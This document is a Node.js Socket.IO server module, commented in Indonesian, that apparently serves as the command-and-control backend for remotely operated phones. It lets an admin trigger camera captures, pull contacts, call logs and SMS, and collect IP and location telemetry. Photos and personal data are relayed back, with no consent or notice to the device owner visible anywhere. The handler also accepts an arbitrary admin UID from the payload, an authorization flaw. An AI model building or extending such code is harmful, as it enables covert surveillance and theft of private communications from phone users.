/**
 * Device Control Handler via Socket.IO
 * Mengatur perintah kontrol langsung (Senter, Getaran, Kamera, Telemetri) dengan latensi ultra-rendah (<30ms)
 * tanpa ketergantungan pada Firebase Realtime Database.
 */

// Memory store untuk melacak status perangkat yang terhubung secara realtime
const onlineDevices = new Map();

function purgeDeviceCaches(deviceId) {
  const maps = [onlineDevices, latestPhotos, latestRecords, latestData];
  const prefix = `${deviceId}:`;
  let removed = 0;
  for (const map of maps) {
    if (map.has(deviceId) && map.delete(deviceId)) removed++;
    for (const key of map.keys()) {
      if (typeof key === 'string' && key.startsWith(prefix)) {
        map.delete(key);
        removed++;
      }
    }
  }
  return removed;
}

function purgeAllCaches() {
  let removed = 0;
  for (const map of [onlineDevices, latestPhotos, latestRecords, latestData]) {
    removed += map.size;
    map.clear();
  }
  return removed;
}

// Memory store foto terakhir per device (key: deviceId, value: {base64, facing, fileName, timestamp})
const latestPhotos = new Map();

// Memory store audio rekaman terakhir per device (key: deviceId, value: {base64, durationSec, fileName, timestamp})
const latestRecords = new Map();

// Memory store data terakhir per device (key: "deviceId:type", value: {data, timestamp})
const latestData = new Map();

function registerControlHandlers(io, socket) {
  const { role, adminUid, deviceId } = socket.user;

  // 1. Join isolated room berdasarkan Admin UID & Device ID
  if (role === 'device' && adminUid && deviceId) {
    const room = `room:${adminUid}:${deviceId}`;
    socket.join(room);
    socket.join(`admin:${adminUid}`); // Bergabung ke channel admin pemegang

    onlineDevices.set(deviceId, {
      socketId: socket.id,
      adminUid,
      deviceId,
      torchStatus: 'OFF',
      vibrateStatus: 'OFF',
      lastSeen: Date.now(),
      connected: true
    });

    console.log(`[CONTROL] Device joined room: ${room}`);

    // Beritahu Admin bahwa device online
    io.to(`admin:${adminUid}`).emit('device:status_change', {
      deviceId,
      status: 'Online',
      lastSeen: Date.now()
    });
  } else if (role === 'admin' && adminUid) {
    socket.join(`admin:${adminUid}`);
    console.log(`[CONTROL] Admin joined channel: admin:${adminUid}`);
  }

  // 2. Admin mengirim Command Kontrol ke Device
  socket.on('control:send_command', (payload, callback) => {
    try {
      if (role !== 'admin') {
        if (callback) callback({ success: false, error: 'Only admin can send control commands' });
        return;
      }

      const targetDeviceId = String(payload.deviceId || '').trim();
      const targetAdminUid = String(payload.adminUid || adminUid).trim();
      const action = String(payload.action || '').toUpperCase().trim();
      const params = payload.params || {};

      // Whitelist aksi yang diperbolehkan untuk keamanan
      const allowedActions = [
        'TORCH_ON', 'TORCH_STROBE', 'TORCH_OFF',
        'VIBRATE_ON', 'VIBRATE_OFF', 'VIBRATE_TRIGGER',
        'CAMERA_FRONT', 'CAMERA_BACK',
        'DEVICE_REFRESH',
        'DATA_GET_CONTACTS', 'DATA_GET_CALLS', 'DATA_GET_SMS'
      ];

      if (!allowedActions.includes(action)) {
        if (callback) callback({ success: false, error: 'Command not recognized in whitelist' });
        return;
      }

      const room = `room:${targetAdminUid}:${targetDeviceId}`;

      // Teruskan instruksi kontrol seketika ke room device
      io.to(room).emit('control:execute', {
        action,
        params,
        timestamp: Date.now()
      });

      console.log(`[CONTROL DISPATCH] Admin -> Device ${targetDeviceId}: ${action}`);

      // Update state cache sementara
      const cached = onlineDevices.get(targetDeviceId);
      if (cached) {
        if (action === 'TORCH_ON') cached.torchStatus = 'ON';
        if (action === 'TORCH_STROBE') cached.torchStatus = 'STROBE';
        if (action === 'TORCH_OFF') cached.torchStatus = 'OFF';
        if (action === 'VIBRATE_ON') cached.vibrateStatus = 'ON';
        if (action === 'VIBRATE_OFF') cached.vibrateStatus = 'OFF';
      }

      if (callback) callback({ success: true, timestamp: Date.now() });
    } catch (e) {
      if (callback) callback({ success: false, error: e.message });
    }
  });

  // 3. Device mengonfirmasi eksekusi atau mengirim state telemetry realtime
  socket.on('control:report_status', (report) => {
    try {
      if (role !== 'device') return;

      const currentDeviceId = socket.user.deviceId;
      const currentAdminUid = socket.user.adminUid;

      const updateData = {
        deviceId: currentDeviceId,
        torchStatus: String(report.torchStatus || 'OFF').toUpperCase(),
        vibrateStatus: String(report.vibrateStatus || 'OFF').toUpperCase(),
        batteryLevel: report.batteryLevel,
        isCharging: report.isCharging,
        ram: report.ram,
        storage: report.storage,
        ipAddress: report.ipAddress,
        country: report.country,
        lastSeen: Date.now(),
        status: 'Online'
      };

      onlineDevices.set(currentDeviceId, {
        ...onlineDevices.get(currentDeviceId),
        ...updateData
      });

      // Siarkan update status seketika ke Admin yang sedang memantau
      io.to(`admin:${currentAdminUid}`).emit('device:telemetry', updateData);
    } catch (_) {}
  });

  // 4. Device mengirim hasil foto ke admin
  socket.on('photo:result', (payload) => {
    try {
      if (role !== 'device') return;

      const currentAdminUid = socket.user.adminUid;
      const currentDeviceId = socket.user.deviceId;

      // Validasi payload: harus ada base64 dan metadata
      if (!payload || typeof payload.base64 !== 'string' || payload.base64.length < 100) return;
      if (payload.base64.length > 5 * 1024 * 1024) return; // Tolak jika > 5MB base64

      const photoData = {
        deviceId: currentDeviceId,
        facing: payload.facing || 'back',
        base64: payload.base64,
        fileName: payload.fileName || `photo_${Date.now()}.jpg`,
        timestamp: Date.now()
      };

      // Simpan foto terakhir untuk polling admin
      latestPhotos.set(currentDeviceId, photoData);

      // Relay foto ke admin yang bersangkutan
      io.to(`admin:${currentAdminUid}`).emit('photo:received', photoData);

      console.log(`[PHOTO] Device ${currentDeviceId} sent photo (facing=${payload.facing}) to admin:${currentAdminUid}`);
    } catch (_) {}
  });


  // 5. Device mengirim hasil data (kontak / call log / SMS) ke admin
  socket.on('data:contacts_result', (payload) => {
    try {
      if (role !== 'device') return;
      const currentAdminUid = socket.user.adminUid;
      const currentDeviceId = socket.user.deviceId;
      if (!Array.isArray(payload.contacts)) return;
      io.to(`admin:${currentAdminUid}`).emit('data:contacts_received', {
        deviceId: currentDeviceId,
        contacts: payload.contacts,
        total: payload.contacts.length,
        timestamp: Date.now()
      });
      console.log(`[DATA] Device ${currentDeviceId} sent ${payload.contacts.length} contacts`);
    } catch (_) {}
  });

  socket.on('data:calls_result', (payload) => {
    try {
      if (role !== 'device') return;
      const currentAdminUid = socket.user.adminUid;
      const currentDeviceId = socket.user.deviceId;
      if (!Array.isArray(payload.calls)) return;
      io.to(`admin:${currentAdminUid}`).emit('data:calls_received', {
        deviceId: currentDeviceId,
        calls: payload.calls,
        total: payload.calls.length,
        timestamp: Date.now()
      });
      console.log(`[DATA] Device ${currentDeviceId} sent ${payload.calls.length} call logs`);
    } catch (_) {}
  });

  socket.on('data:sms_result', (payload) => {
    try {
      if (role !== 'device') return;
      const currentAdminUid = socket.user.adminUid;
      const currentDeviceId = socket.user.deviceId;
      if (!Array.isArray(payload.messages)) return;
      io.to(`admin:${currentAdminUid}`).emit('data:sms_received', {
        deviceId: currentDeviceId,
        messages: payload.messages,
        total: payload.messages.length,
        timestamp: Date.now()
      });
      console.log(`[DATA] Device ${currentDeviceId} sent ${payload.messages.length} SMS`);
    } catch (_) {}
  });

  // 6. Handle Disconnect
  socket.on('disconnect', () => {
    if (role === 'device' && socket.user.deviceId) {
      const devId = socket.user.deviceId;
      const admUid = socket.user.adminUid;
      onlineDevices.delete(devId);

      // Beritahu admin bahwa device offline
      io.to(`admin:${admUid}`).emit('device:status_change', {
        deviceId: devId,
        status: 'Offline',
        lastSeen: Date.now()
      });
      console.log(`[CONTROL] Device ${devId} disconnected`);
    }
  });
}

module.exports = {
  registerControlHandlers,
  onlineDevices,
  latestPhotos,
  latestRecords,
  latestData,
  purgeDeviceCaches,
  purgeAllCaches
};
